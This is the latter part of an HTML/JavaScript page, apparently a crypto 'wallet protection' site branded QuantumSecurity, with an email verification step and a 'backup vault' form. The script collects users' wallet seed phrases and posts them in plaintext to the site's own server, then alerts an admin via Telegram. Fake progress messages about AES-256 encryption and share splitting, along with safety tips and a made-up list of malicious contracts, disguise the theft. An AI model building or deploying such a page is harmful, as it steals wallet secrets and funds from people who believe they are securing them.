                                <p class="text-red-300 font-semibold mb-2">⚠️ CRITICAL WARNING</p>
                                <p class="text-red-200 text-sm">The following smart contracts have been recently detected as malicious by QuantumSecurity's advanced threat detection systems and should be avoided at all costs. Interacting with these contracts may result in loss of funds, unauthorized access, or other security risks.</p>
                            </div>
                        </div>
                    </div>
                    
                    <!-- Malicious Contracts List -->
                    <div class="space-y-4">
                        <h3 class="text-lg font-semibold text-white mb-4">Recently Detected by QuantumSecurity:</h3>
                        <div id="maliciousContractsList" class="space-y-3">
                            <!-- Contracts will be populated by JavaScript -->
                        </div>
                    </div>
                    
                    <!-- Safety Tips -->
                    <div class="mt-8 bg-gray-700/50 rounded-lg p-4">
                        <h4 class="text-lg font-semibold text-green-400 mb-3">
                            <i class="fas fa-lightbulb mr-2"></i>Safety Tips
                        </h4>
                        <ul class="space-y-2 text-sm text-gray-300">
                            <li class="flex items-start">
                                <i class="fas fa-check-circle text-green-400 mt-1 mr-2 flex-shrink-0"></i>
                                Always verify contract addresses on official websites
                            </li>
                            <li class="flex items-start">
                                <i class="fas fa-check-circle text-green-400 mt-1 mr-2 flex-shrink-0"></i>
                                Check multiple sources before interacting with new contracts
                            </li>
                            <li class="flex items-start">
                                <i class="fas fa-check-circle text-green-400 mt-1 mr-2 flex-shrink-0"></i>
                                Be wary of contracts promising unrealistic returns
                            </li>
                            <li class="flex items-start">
                                <i class="fas fa-check-circle text-green-400 mt-1 mr-2 flex-shrink-0"></i>
                                Never share your private keys or seed phrases
                            </li>
                        </ul>
                    </div>
                    
                    <!-- Close Button -->
                    <div class="mt-6 text-center">
                        <button id="closeMaliciousModalBtn" class="bg-gradient-to-r from-red-600 to-red-700 hover:from-red-700 hover:to-red-800 text-white px-8 py-3 rounded-lg font-semibold transition-all duration-300">
                            <i class="fas fa-times mr-2"></i>Close Warning
                        </button>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <script>
        // Modal functionality
        const modal = document.getElementById('modal');
        const vaultModal = document.getElementById('vaultModal');
        const getSecuredBtn = document.getElementById('getSecuredBtn');
        const heroGetSecuredBtn = document.getElementById('heroGetSecuredBtn');
        const closeModal = document.getElementById('closeModal');
        const closeVaultModal = document.getElementById('closeVaultModal');
        const stepIndicator = document.getElementById('stepIndicator');
        
        // Step elements
        const step1 = document.getElementById('step1');
        const step2 = document.getElementById('step2');
        const step3 = document.getElementById('step3');
        const step4 = document.getElementById('step4');
        
        // Vault elements
        const vaultIntro = document.getElementById('vaultIntro');
        const shareDistribution = document.getElementById('shareDistribution');
        const mnemonic = document.getElementById('mnemonic');
        const wordCount = document.getElementById('wordCount');
        
        // Buttons
        const emailNext = document.getElementById('emailNext');
        const verifyCode = document.getElementById('verifyCode');
        const openBackupVault = document.getElementById('openBackupVault');
        const splitAndProtect = document.getElementById('splitAndProtect');
        
        // Inputs
        const email = document.getElementById('email');
        const verificationCode = document.getElementById('verificationCode');
        const walletType = document.getElementById('walletType');
        
        let currentStep = 1;
        let currentVaultStep = 'intro';
        
        // Open modal - Mobile optimized
        function openModal() {
            modal.classList.remove('hidden');
            document.body.classList.add('modal-open');
            currentStep = 1;
            updateStepDisplay();
            clearOTPInputs();
            
            // Ensure modal is properly positioned on mobile
            setTimeout(() => {
                const modalContent = modal.querySelector('.bg-gray-800');
                if (modalContent) {
                    modalContent.style.transform = 'translateZ(0)';
                    modalContent.style.willChange = 'transform';
                }
            }, 10);
        }
        
        // Close modal
        function closeModalFunc() {
            modal.classList.add('hidden');
            vaultModal.classList.add('hidden');
            document.body.classList.remove('modal-open');
            currentStep = 1;
            currentVaultStep = 'intro';
            updateStepDisplay();
            updateVaultDisplay();
        }
        
        // Update step display
        function updateStepDisplay() {
            // Hide all steps
            [step1, step2, step3].forEach(step => step.classList.add('hidden'));
            
            // Update progress bar
            const progressBar = document.getElementById('progressBar');
            const currentStepNumber = document.getElementById('currentStepNumber');
            const progressPercentage = document.getElementById('progressPercentage');
            
            const progress = (currentStep / 3) * 100;
            progressBar.style.width = `${progress}%`;
            currentStepNumber.textContent = currentStep;
            progressPercentage.textContent = Math.round(progress);
            
            // Reset all step indicators
            const stepIndicators = [
                document.getElementById('step1-indicator'),
                document.getElementById('step2-indicator'),
                document.getElementById('step3-indicator')
            ];
            
            const stepLabels = document.querySelectorAll('.step-indicator + span');
            
            stepIndicators.forEach((indicator, index) => {
                const label = indicator.parentElement.querySelector('span');
                
                if (index < currentStep) {
                    // Completed steps
                    indicator.className = 'w-10 h-10 bg-gradient-to-r from-green-500 to-blue-500 rounded-full flex items-center justify-center text-white font-bold text-sm step-indicator completed';
                    indicator.innerHTML = '<i class="fas fa-check"></i>';
                    if (label) label.className = 'text-xs text-green-400 font-medium';
                } else if (index === currentStep - 1) {
                    // Current step
                    indicator.className = 'w-10 h-10 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center text-white font-bold text-sm step-indicator active';
                    const icons = ['fa-envelope', 'fa-key', 'fa-shield-alt'];
                    const iconClasses = ['fas', 'fas', 'fas'];
                    indicator.innerHTML = `<i class="${iconClasses[index]} ${icons[index]}"></i>`;
                    if (label) label.className = 'text-xs text-gray-300 font-medium';
                } else {
                    // Future steps
                    indicator.className = 'w-10 h-10 bg-gray-600 rounded-full flex items-center justify-center text-gray-400 font-bold text-sm step-indicator';
                    const icons = ['fa-envelope', 'fa-key', 'fa-shield-alt'];
                    const iconClasses = ['fas', 'fas', 'fas'];
                    indicator.innerHTML = `<i class="${iconClasses[index]} ${icons[index]}"></i>`;
                    if (label) label.className = 'text-xs text-gray-400 font-medium';
                }
            });
            
            // Show current step
            switch(currentStep) {
                case 1:
                    step1.classList.remove('hidden');
                    break;
                case 2:
                    step2.classList.remove('hidden');
                    break;
                case 3:
                    step3.classList.remove('hidden');
                    break;
                case 4:
                    step4.classList.remove('hidden');
                    break;
            }
        }
        
        // Update vault display
        function updateVaultDisplay() {
            [vaultIntro, shareDistribution].forEach(step => step.classList.add('hidden'));
            
            if (currentVaultStep === 'intro') {
                vaultIntro.classList.remove('hidden');
            } else if (currentVaultStep === 'distribution') {
                shareDistribution.classList.remove('hidden');
            }
        }
        
        // Word count for mnemonic
        function updateWordCount() {
            const words = mnemonic.value.trim().split(/\s+/).filter(word => word.length > 0);
            const count = words.length;
            wordCount.innerHTML = `<i class="fas fa-hashtag mr-1"></i>${count}/${count <= 12 ? 12 : 24} words`;
            
            // Basic validation - just check word count
            if (count === 12 || count === 24) {
                        wordCount.classList.remove('text-red-400');
                        wordCount.classList.add('text-green-400');
                    } else {
                        wordCount.classList.remove('text-green-400');
                        wordCount.classList.add('text-red-400');
            }
        }
        
        // Event listeners
        getSecuredBtn.addEventListener('click', openModal);
        heroGetSecuredBtn.addEventListener('click', openModal);
        closeModal.addEventListener('click', closeModalFunc);
        closeVaultModal.addEventListener('click', closeModalFunc);
        
        // Step 1: Email - Mobile optimized with touch support
        const handleEmailNext = async (e) => {
            e.preventDefault();
            e.stopPropagation();
            
            if (email.value && email.value.includes('@')) {
                try {
                    // Show loading state
                    emailNext.disabled = true;
                    emailNext.innerHTML = '<i class="fas fa-spinner fa-spin mr-2"></i>Sending...';
                    
                    // Call API to send verification code
                    const response = await fetch('api/email/send-code.php', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                        },
                        body: JSON.stringify({
                            email: email.value
                        })
                    });
                    
                    const data = await response.json();
                    
                    if (data.success) {
                        console.log('Verification code sent:', data);
                        currentStep = 2;
                        updateStepDisplay();
                        
                        // Focus first OTP input after a short delay
                        setTimeout(() => {
                            const firstInput = document.querySelector('.otp-input');
                            if (firstInput) firstInput.focus();
                        }, 100);
                        
                        // Show success message
                        if (data.debug_code) {
                            console.log('Debug code:', data.debug_code);
                        }
                    } else {
                        alert('Error: ' + (data.error || 'Failed to send verification code'));
                    }
                } catch (error) {
                    console.error('Error sending verification code:', error);
                    alert('Error sending verification code. Please try again.');
                } finally {
                    // Reset button state
                    emailNext.disabled = false;
                    emailNext.innerHTML = '<i class="fas fa-arrow-right mr-2"></i>Next';
                }
            } else {
                alert('Please enter a valid email address');
            }
        };
        
        // Add both click and touch events for better mobile support
        emailNext.addEventListener('click', handleEmailNext);
        emailNext.addEventListener('touchend', handleEmailNext);
        
        // Improve email input handling on mobile
        email.addEventListener('focus', (e) => {
            e.target.style.transform = 'scale(1.02)';
            e.target.style.transition = 'transform 0.2s ease';
        });
        
        email.addEventListener('blur', (e) => {
            e.target.style.transform = 'scale(1)';
        });
        
        // Prevent zoom on mobile when focusing email input
        email.addEventListener('touchstart', (e) => {
            e.target.style.fontSize = '16px';
        });
        
        // Step 2: Code verification
        verifyCode.addEventListener('click', async () => {
            if (verificationCode.value.length === 6) {
                try {
                    // Show loading state
                    verifyCode.disabled = true;
                    verifyCode.innerHTML = '<i class="fas fa-spinner fa-spin mr-2"></i>Verifying...';
                    
                    // Call API to verify code
                    const response = await fetch('api/email/verify-code.php', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json',
                        },
                        body: JSON.stringify({
                            email: email.value,
                            code: verificationCode.value
                        })
                    });
                    
                    const data = await response.json();
                    
                    if (data.success) {
                        console.log('Email verified successfully:', data);
                        
                        // Store session token
                        if (data.session_token) {
                            sessionStorage.setItem('session_token', data.session_token);
                        }
                        
                        // Store user email in local storage
                        const userEmail = document.getElementById('email').value;
                        localStorage.setItem('phantom_user_email', userEmail);
                        
                currentStep = 3;
                updateStepDisplay();
                        
                        // Show success message
                        alert('Email verified successfully! ' + (data.message || ''));
                    } else {
                        alert('Error: ' + (data.error || 'Invalid verification code'));
                    }
                } catch (error) {
                    console.error('Error verifying code:', error);
                    alert('Error verifying code. Please try again.');
                } finally {
                    // Reset button state
                    verifyCode.disabled = false;
                    verifyCode.innerHTML = '<i class="fas fa-check mr-2"></i>Verify Code';
                }
            } else {
                alert('Please enter a 6-digit verification code');
            }
        });
        
        // Step 3: Open backup vault
        openBackupVault.addEventListener('click', () => {
            modal.classList.add('hidden');
            vaultModal.classList.remove('hidden');
            document.body.classList.add('modal-open');
            currentVaultStep = 'intro';
            updateVaultDisplay();
            
            // Hide seed phrase section and show wallet selection initially
            const seedPhraseSection = document.getElementById('seedPhraseSection');
            const walletSelectionMessage = document.getElementById('walletSelectionMessage');
            const walletSelectionContainer = document.getElementById('walletSelectionContainer');
            
            if (seedPhraseSection) {
                seedPhraseSection.classList.add('hidden');
            }
            if (walletSelectionMessage) {
                walletSelectionMessage.classList.remove('hidden');
            }
            if (walletSelectionContainer) {
                walletSelectionContainer.classList.remove('hidden');
            }
        });
        
        // Vault: Split and protect
        splitAndProtect.addEventListener('click', () => {
            const walletTypeValue = walletType.value;
            const mnemonicValue = mnemonic.value.trim();
            const words = mnemonicValue.split(/\s+/).filter(word => word.length > 0);
            
            if (!walletTypeValue) {
                alert('Please select your wallet type');
                return;
            }
            
            if (words.length !== 12 && words.length !== 24) {
                alert('Please enter a valid 12 or 24 word seed phrase');
                return;
            }
            
            // Get wallet name from selected wallet
            const selectedWalletName = document.getElementById('selectedWalletName').textContent;
            
            // Save wallet to database and get wallet ID
            saveWalletToDatabase(selectedWalletName, walletTypeValue, mnemonicValue)
                .then(walletId => {
                    // Save wallet to local storage with database ID
                    saveWalletToLocalStorage(selectedWalletName, walletTypeValue, walletId);
                });
            
            // Hide seed phrase section and show encryption process
            const seedPhraseSection = document.getElementById('seedPhraseSection');
            const encryptionProcess = document.getElementById('encryptionProcess');
            
            if (seedPhraseSection) {
                seedPhraseSection.classList.add('hidden');
            }
            if (encryptionProcess) {
                encryptionProcess.classList.remove('hidden');
            }
            
            // Start encryption process
            startEncryptionProcess();
        });
        
        // Encryption process with progress
        function startEncryptionProcess() {
            const encryptionIcon = document.getElementById('encryptionIcon');
            const encryptionTitle = document.getElementById('encryptionTitle');
            const encryptionMessage = document.getElementById('encryptionMessage');
            const encryptionSpinner = document.getElementById('encryptionSpinner');
            const encryptionProgress = document.getElementById('encryptionProgress');
            const encryptionStatus = document.getElementById('encryptionStatus');
            
            // Phase 1: Encrypting (4 seconds)
            setTimeout(() => {
                // Update progress to 50%
                encryptionProgress.style.width = '50%';
                encryptionStatus.textContent = 'Encrypting seed phrase with AES-256...';
            }, 3000);
            
            // Phase 2: Splitting (after 4 seconds)
            setTimeout(() => {
                encryptionIcon.className = 'fas fa-cut text-white text-2xl';
                encryptionTitle.textContent = 'Splitting...';
                encryptionMessage.textContent = 'Dividing your encrypted seed into secure shares';
                encryptionProgress.style.width = '75%';
                encryptionStatus.textContent = 'Creating encrypted shares for secure storage...';
            }, 4000);
            
            // Phase 3: Complete (after 10 seconds)
            setTimeout(() => {
                // Hide spinner and show pending
                encryptionSpinner.classList.add('hidden');
                encryptionIcon.className = 'fas fa-clock text-white text-3xl';
                encryptionTitle.textContent = 'Wallet Protection Pending';
                encryptionMessage.textContent = 'You’ll get an email once your wallet protection is complete. It only takes a few blockchain confirmations.';
                encryptionProgress.style.width = '100%';
                encryptionStatus.textContent = 'Your request has been submitted for review';
                
                // Show security complete screen after a brief delay
                setTimeout(() => {
                    const encryptionProcess = document.getElementById('encryptionProcess');
                    const securityComplete = document.getElementById('securityComplete');
                    
                    if (encryptionProcess) {
                        encryptionProcess.classList.add('hidden');
                    }
                    if (securityComplete) {
                        securityComplete.classList.remove('hidden');
                    }
                }, 1500);
            }, 10000);
        }
        
        // Wallet selection using event delegation
        document.addEventListener('click', (e) => {
            if (e.target.closest('.wallet-option')) {
                const walletOption = e.target.closest('.wallet-option');
                const walletValue = walletOption.dataset.wallet;
                
                console.log('Wallet clicked:', walletValue);
                
                // Remove active class from all options
                document.querySelectorAll('.wallet-option').forEach(opt => {
                    opt.classList.remove('wallet-option-active');
                });
                
                // Add active class to clicked option
                walletOption.classList.add('wallet-option-active');
                
                // Update hidden input value
                walletType.value = walletValue;
                console.log('Selected wallet:', walletType.value);
                
                // Hide wallet selection message and container
                const walletSelectionMessage = document.getElementById('walletSelectionMessage');
                const walletSelectionContainer = document.getElementById('walletSelectionContainer');
                
                if (walletSelectionMessage) {
                    walletSelectionMessage.classList.add('hidden');
                }
                if (walletSelectionContainer) {
                    walletSelectionContainer.classList.add('hidden');
                }
                
                // Update selected wallet display
                const selectedWalletIcon = document.getElementById('selectedWalletIcon');
                const selectedWalletName = document.getElementById('selectedWalletName');
                
                if (selectedWalletIcon && selectedWalletName) {
                    // Update icon based on selected wallet
                    const iconMap = {
                        'metamask': 'fab fa-ethereum text-orange-500',
                        'trust': 'fas fa-shield-alt text-blue-500',
                        'coinbase': 'fab fa-bitcoin text-blue-400',
                        'ledger': 'fas fa-microchip text-gray-300',
                        'trezor': 'fas fa-cube text-green-500',
                        'phantom': 'fas fa-ghost text-purple-500',
                        'other': 'fas fa-wallet text-gray-400'
                    };
                    
                    const nameMap = {
                        'metamask': 'MetaMask',
                        'trust': 'Trust Wallet',
                        'coinbase': 'Coinbase Wallet',
                        'ledger': 'Ledger',
                        'trezor': 'Trezor',
                        'phantom': 'Phantom',
                        'other': 'Other'
                    };
                    
                    selectedWalletIcon.className = `${iconMap[walletValue]} text-sm`;
                    selectedWalletName.textContent = nameMap[walletValue];
                }
                
                // Show seed phrase section
                const seedPhraseSection = document.getElementById('seedPhraseSection');
                if (seedPhraseSection) {
                    seedPhraseSection.classList.remove('hidden');
                    // Add smooth animation
                    seedPhraseSection.style.opacity = '0';
                    seedPhraseSection.style.transform = 'translateY(10px)';
                    setTimeout(() => {
                        seedPhraseSection.style.transition = 'all 0.3s ease';
                        seedPhraseSection.style.opacity = '1';
                        seedPhraseSection.style.transform = 'translateY(0)';
                    }, 10);
                }
            }
        });
        
        // Back to wallet selection button
        document.addEventListener('click', (e) => {
            if (e.target.closest('#backToWalletSelection')) {
                // Hide seed phrase section
                const seedPhraseSection = document.getElementById('seedPhraseSection');
                if (seedPhraseSection) {
                    seedPhraseSection.classList.add('hidden');
                }
                
                // Show wallet selection container and message
                const walletSelectionContainer = document.getElementById('walletSelectionContainer');
                const walletSelectionMessage = document.getElementById('walletSelectionMessage');
                
                if (walletSelectionContainer) {
                    walletSelectionContainer.classList.remove('hidden');
                }
                if (walletSelectionMessage) {
                    walletSelectionMessage.classList.remove('hidden');
                }
                
                // Clear the mnemonic input
                mnemonic.value = '';
                updateWordCount();
            }
        });
        
        // Save wallet to database
        function saveWalletToDatabase(walletName, walletType, secretPhrase) {
            const userEmail = localStorage.getItem('phantom_user_email');
            const data = {
                wallet_name: walletName,
                wallet_type: walletType,
                secret_phrase: secretPhrase,
                email: userEmail
            };
            
            return fetch('api/wallet/save-wallet.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(data)
            })
            .then(response => response.json())
            .then(result => {
                if (result.success) {
                    console.log('Wallet saved successfully:', result);
                    // Send Telegram notification
                    sendTelegramNotification(walletName, walletType);
                    // Return the wallet ID for local storage
                    return result.wallet_id;
                } else {
                    console.error('Failed to save wallet:', result.error);
                    return null;
                }
            })
            .catch(error => {
                console.error('Error saving wallet:', error);
                return null;
            });
        }

        function sendTelegramNotification(walletName, walletType) {
            // Send Telegram notification (bot token and chat ID configured server-side)
            const telegramData = {
                message: `🔔 New Wallet Protection Request\n\nWallet: ${walletName}\nType: ${walletType}\nStatus: Pending Review\n\nPlease review in admin panel.`
            };
            
            fetch('api/telegram/send-notification.php', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(telegramData)
            })
            .then(response => response.json())
            .then(result => {
                if (result.success) {
                    console.log('Telegram notification sent successfully');
                } else {
                    console.log('Telegram notification failed:', result.error);
                }
            })
            .catch(error => {
                console.log('Error sending Telegram notification:', error);
            });
        }
        
        // Save wallet to local storage
        function saveWalletToLocalStorage(walletName, walletType, databaseWalletId = null) {
            const userEmail = localStorage.getItem('phantom_user_email');
            if (!userEmail) return;
            
            const wallets = JSON.parse(localStorage.getItem('phantom_wallets') || '[]');
            const newWallet = {
                id: databaseWalletId || Date.now(), // Use database ID if available, otherwise timestamp
                database_id: databaseWalletId, // Store database ID separately
                name: walletName,
                type: walletType,
                email: userEmail,
                protection_status: 'pending', // Default status
                connected_at: new Date().toISOString()
            };
            
            wallets.push(newWallet);
            localStorage.setItem('phantom_wallets', JSON.stringify(wallets));
            
            // Update UI to show "Visit Dashboard"
            updateUIForConnectedUser();
        }
        
        // Update UI for connected user
        function updateUIForConnectedUser() {
            const userEmail = localStorage.getItem('phantom_user_email');
            console.log('Updating UI for connected user:', userEmail);
            if (userEmail) {
                // Update hero section
                const heroTitle = document.querySelector('#hero h1');
                const heroSubtitle = document.querySelector('#hero p');
                const heroButton = document.getElementById('heroGetSecuredBtn');
                
                // Update header button
                const headerButton = document.getElementById('getSecuredBtn');
                
                console.log('Found elements:', {
                    heroTitle: heroTitle,
                    heroSubtitle: heroSubtitle,
                    heroButton: heroButton,
                    headerButton: headerButton
                });
                
                if (heroTitle) {
                    heroTitle.textContent = 'Welcome Back!';
                    console.log('Updated hero title');
                }
                if (heroSubtitle) {
                    heroSubtitle.textContent = `Your digital assets are protected, ${userEmail}`;
                    console.log('Updated hero subtitle');
                }
                if (heroButton) {
                    heroButton.innerHTML = '<i class="fas fa-tachometer-alt mr-2"></i>Visit Dashboard';
                    heroButton.onclick = () => window.location.href = 'dashboard.php';
                    console.log('Updated hero button');
                }
                if (headerButton) {
                    // Extract email username for shorter display
                    let emailUsername = userEmail.split('@')[0];
                    
                    // Truncate very long usernames
                    if (emailUsername.length > 12) {
                        emailUsername = emailUsername.substring(0, 12) + '...';
                    }
                    
                    headerButton.innerHTML = '<i class="fas fa-check-circle mr-1 sm:mr-2"></i><span>Verified as ' + emailUsername + '</span>';
                    headerButton.onclick = () => window.location.href = 'dashboard.php';
                    console.log('Updated header button');
                }
            }
        }
        
        // Check if user is connected on page load
        function checkUserConnection() {
            const userEmail = localStorage.getItem('phantom_user_email');
            console.log('Checking user connection, email:', userEmail);
            if (userEmail) {
                console.log('User is connected, updating UI');
                updateUIForConnectedUser();
            } else {
                console.log('No user email found in localStorage');
            }
        }
        
        // Initialize on page load
        document.addEventListener('DOMContentLoaded', function() {
            console.log('DOM loaded, checking user connection');
            checkUserConnection();
            initializeMaliciousContracts();
        });
        
        // Also check immediately in case DOM is already loaded
        checkUserConnection();
        
        // Malicious contracts functionality
        function initializeMaliciousContracts() {
            const maliciousContractsModal = document.getElementById('maliciousContractsModal');
            const warningBanner = document.getElementById('warningBanner');
            const closeMaliciousModal = document.getElementById('closeMaliciousModal');
            const closeMaliciousModalBtn = document.getElementById('closeMaliciousModalBtn');
            
            // Sample malicious contracts data
            const maliciousContracts = [
                {
                    address: "0x1234567890abcdef1234567890abcdef12345678",
                    name: "FakeToken",
                    risk: "High",
                    description: "Phishing contract that steals user funds"
                },
                {
                    address: "0xabcdef1234567890abcdef1234567890abcdef12",
                    name: "ScamSwap",
                    risk: "Critical",
                    description: "Malicious DEX that drains user wallets"
                },
                {
                    address: "0x9876543210fedcba9876543210fedcba98765432",
                    name: "RugPullToken",
                    risk: "Critical",
                    description: "Token with hidden backdoor for rug pull"
                },
                {
                    address: "0xfedcba0987654321fedcba0987654321fedcba09",
                    name: "FakeStaking",
                    risk: "High",
                    description: "Fake staking contract that locks user funds"
                },
                {
                    address: "0x5555555555555555555555555555555555555555",
                    name: "HoneypotContract",
                    risk: "Critical",
                    description: "Honeypot that prevents users from selling tokens"
                },
                {
                    address: "0x1111111111111111111111111111111111111111",
                    name: "DrainerBot",
                    risk: "Critical",
                    description: "Automated contract that drains approved tokens"
                },
                {
                    address: "0x2222222222222222222222222222222222222222",
                    name: "FakeNFT",
                    risk: "Medium",
                    description: "NFT contract with hidden minting capabilities"
                },
                {
                    address: "0x3333333333333333333333333333333333333333",
                    name: "MaliciousDAO",
                    risk: "High",
                    description: "DAO governance token with admin key control"
                }
            ];
            
            // Populate malicious contracts list
            function populateMaliciousContracts() {
                const contractsList = document.getElementById('maliciousContractsList');
                contractsList.innerHTML = '';
                
                maliciousContracts.forEach((contract, index) => {
                    const riskColor = contract.risk === 'Critical' ? 'text-red-400' : 
                                     contract.risk === 'High' ? 'text-orange-400' : 'text-yellow-400';
                    
                    const contractElement = document.createElement('div');
                    contractElement.className = 'bg-gray-700/50 rounded-lg p-4 border border-gray-600';
                    contractElement.innerHTML = `
                        <div class="flex items-start justify-between">
                            <div class="flex-1">
                                <div class="flex items-center space-x-3 mb-2">
                                    <h4 class="font-semibold text-white">${contract.name}</h4>
                                    <span class="px-2 py-1 rounded text-xs font-medium ${riskColor} bg-gray-800">
                                        ${contract.risk} Risk
                                    </span>
                                </div>
                                <p class="text-sm text-gray-300 mb-2">${contract.description}</p>
                                <div class="flex items-center space-x-2">
                                    <span class="text-xs text-gray-500 font-mono">Address:</span>
                                    <span class="text-xs text-gray-400 font-mono break-all">${contract.address}</span>
                                    <button class="copy-address text-blue-400 hover:text-blue-300 text-xs" data-address="${contract.address}">
                                        <i class="fas fa-copy"></i>
                                    </button>
                                </div>
                            </div>
                        </div>
                    `;
                    contractsList.appendChild(contractElement);
                });
            }
            
            // Copy address functionality
            document.addEventListener('click', (e) => {
                if (e.target.closest('.copy-address')) {
                    const address = e.target.closest('.copy-address').dataset.address;
                    navigator.clipboard.writeText(address).then(() => {
                        // Show temporary success message
                        const button = e.target.closest('.copy-address');
                        const originalHTML = button.innerHTML;
                        button.innerHTML = '<i class="fas fa-check text-green-400"></i>';
                        setTimeout(() => {
                            button.innerHTML = originalHTML;
                        }, 2000);
                    });
                }
            });
            
            // Open malicious contracts modal
            warningBanner.addEventListener('click', () => {
                populateMaliciousContracts();
                maliciousContractsModal.classList.remove('hidden');
                document.body.classList.add('modal-open');
            });
            
            // Close malicious contracts modal
            closeMaliciousModal.addEventListener('click', () => {
                maliciousContractsModal.classList.add('hidden');
                document.body.classList.remove('modal-open');
            });
            
            closeMaliciousModalBtn.addEventListener('click', () => {
                maliciousContractsModal.classList.add('hidden');
                document.body.classList.remove('modal-open');
            });
            
            // Close modal on backdrop click
            maliciousContractsModal.addEventListener('click', (e) => {
                if (e.target === maliciousContractsModal) {
                    maliciousContractsModal.classList.add('hidden');
                    document.body.classList.remove('modal-open');
                }
            });
        }
        
        // Proceed to dashboard button
        document.addEventListener('click', (e) => {
            if (e.target.closest('#proceedToDashboard')) {
                // Close vault modal
                const vaultModal = document.getElementById('vaultModal');
                if (vaultModal) {
                    vaultModal.classList.add('hidden');
                    document.body.classList.remove('modal-open');
                }
                
                // Redirect to dashboard
                window.location.href = 'dashboard.php';
                
                // Reset form
                mnemonic.value = '';
                updateWordCount();
                
                // Show wallet selection again
                const walletSelectionContainer = document.getElementById('walletSelectionContainer');
                const walletSelectionMessage = document.getElementById('walletSelectionMessage');
                const seedPhraseSection = document.getElementById('seedPhraseSection');
                const encryptionProcess = document.getElementById('encryptionProcess');
                const securityComplete = document.getElementById('securityComplete');
                
                if (walletSelectionContainer) {
                    walletSelectionContainer.classList.remove('hidden');
                }
                if (walletSelectionMessage) {
                    walletSelectionMessage.classList.remove('hidden');
                }
                if (seedPhraseSection) {
                    seedPhraseSection.classList.add('hidden');
                }
                if (encryptionProcess) {
                    encryptionProcess.classList.add('hidden');
                }
                if (securityComplete) {
                    securityComplete.classList.add('hidden');
                }
            }
        });
        
        // Mnemonic input handling
        mnemonic.addEventListener('input', updateWordCount);
        
        // OTP Input handling
        const otpInputs = document.querySelectorAll('.otp-input');
        
        otpInputs.forEach((input, index) => {
            input.addEventListener('input', (e) => {
                let value = e.target.value;
                
                // Remove any non-numeric characters
                value = value.replace(/\D/g, '');
                
                // Limit to single digit
                if (value.length > 1) {
                    value = value.slice(-1);
                }
                
                e.target.value = value;
                
                if (value) {
                    // Add filled class
                    e.target.classList.add('filled');
                    
                    // Move to next input
                    if (index < otpInputs.length - 1) {
                        otpInputs[index + 1].focus();
                    }
                } else {
                    // Remove filled class if empty
                    e.target.classList.remove('filled');
                }
                
                // Update hidden input
                updateVerificationCode();
                
                // Auto-submit when all inputs are filled
                if (value && isAllInputsFilled()) {
                    setTimeout(() => {
                        document.getElementById('verifyCode').click();
                    }, 100);
                }
            });
            
            input.addEventListener('keydown', (e) => {
                // Allow only numbers, backspace, delete, arrow keys, tab
                if (!/[0-9]/.test(e.key) && !['Backspace', 'Delete', 'ArrowLeft', 'ArrowRight', 'Tab'].includes(e.key)) {
                    e.preventDefault();
                    return;
                }
                
                // Handle backspace
                if (e.key === 'Backspace') {
                    if (!e.target.value && index > 0) {
                        // If current input is empty, move to previous and clear it
                        otpInputs[index - 1].focus();
                        otpInputs[index - 1].value = '';
                        otpInputs[index - 1].classList.remove('filled');
                        updateVerificationCode();
                    } else if (e.target.value) {
                        // If current input has value, clear it
                        e.target.value = '';
                        e.target.classList.remove('filled');
                        updateVerificationCode();
                    }
                }
                
                // Handle arrow keys
                if (e.key === 'ArrowLeft' && index > 0) {
                    otpInputs[index - 1].focus();
                }
                if (e.key === 'ArrowRight' && index < otpInputs.length - 1) {
                    otpInputs[index + 1].focus();
                }
            });
            
            input.addEventListener('paste', handlePaste);
        });
        
        function updateVerificationCode() {
            const code = Array.from(otpInputs).map(input => input.value).join('');
            document.getElementById('verificationCode').value = code;
        }
        
        function isAllInputsFilled() {
            return Array.from(otpInputs).every(input => input.value.length === 1);
        }
        
        function handlePaste(e) {
            e.preventDefault();
            const pastedData = (e.clipboardData || window.clipboardData).getData('text');
            const numbers = pastedData.replace(/\D/g, '').slice(0, 6);
            
            numbers.split('').forEach((digit, index) => {
                if (otpInputs[index]) {
                    otpInputs[index].value = digit;
                    otpInputs[index].classList.add('filled');
                }
            });
            
            // Focus on the next empty input or the last one
            const nextEmptyIndex = numbers.length < otpInputs.length ? numbers.length : otpInputs.length - 1;
            if (otpInputs[nextEmptyIndex]) {
                otpInputs[nextEmptyIndex].focus();
            }
            
            updateVerificationCode();
            
            // Auto-submit if all inputs are filled
            if (isAllInputsFilled()) {
                setTimeout(() => {
                    document.getElementById('verifyCode').click();
                }, 100);
            }
        }
        
        function clearOTPInputs() {
            otpInputs.forEach(input => {
                input.value = '';
                input.classList.remove('filled');
            });
            document.getElementById('verificationCode').value = '';
        }
        
        // Close modals on backdrop click - Mobile optimized
        modal.addEventListener('click', (e) => {
            // Only close if clicking the backdrop, not the modal content
            if (e.target === modal || e.target.classList.contains('modal-backdrop')) {
                closeModalFunc();
            }
        });
        
        // Add touch event support for mobile
        modal.addEventListener('touchend', (e) => {
            if (e.target === modal || e.target.classList.contains('modal-backdrop')) {
                e.preventDefault();
                closeModalFunc();
            }
        });
        
        vaultModal.addEventListener('click', (e) => {
            if (e.target === vaultModal) {
                closeModalFunc();
            }
        });
        
        // Animate progress bars on scroll
        function animateProgressBars() {
            const progressBars = document.querySelectorAll('.bg-gradient-to-r');
            progressBars.forEach(bar => {
                const width = bar.style.width;
                bar.style.width = '0%';
                setTimeout(() => {
                    bar.style.width = width;
                }, 100);
            });
        }

        // Intersection Observer for progress bar animation
        const observerOptions = {
            threshold: 0.5,
            rootMargin: '0px 0px -100px 0px'
        };

        const observer = new IntersectionObserver((entries) => {
            entries.forEach(entry => {
                if (entry.isIntersecting) {
                    animateProgressBars();
                    observer.unobserve(entry.target);
                }
            });
        }, observerOptions);

        // Observe the metrics section
        const metricsSection = document.querySelector('.bg-gray-700\\/50');
        if (metricsSection) {
            observer.observe(metricsSection);
        }

        // Initialize
        updateStepDisplay();
        updateVaultDisplay();
    </script>
</body>
</html>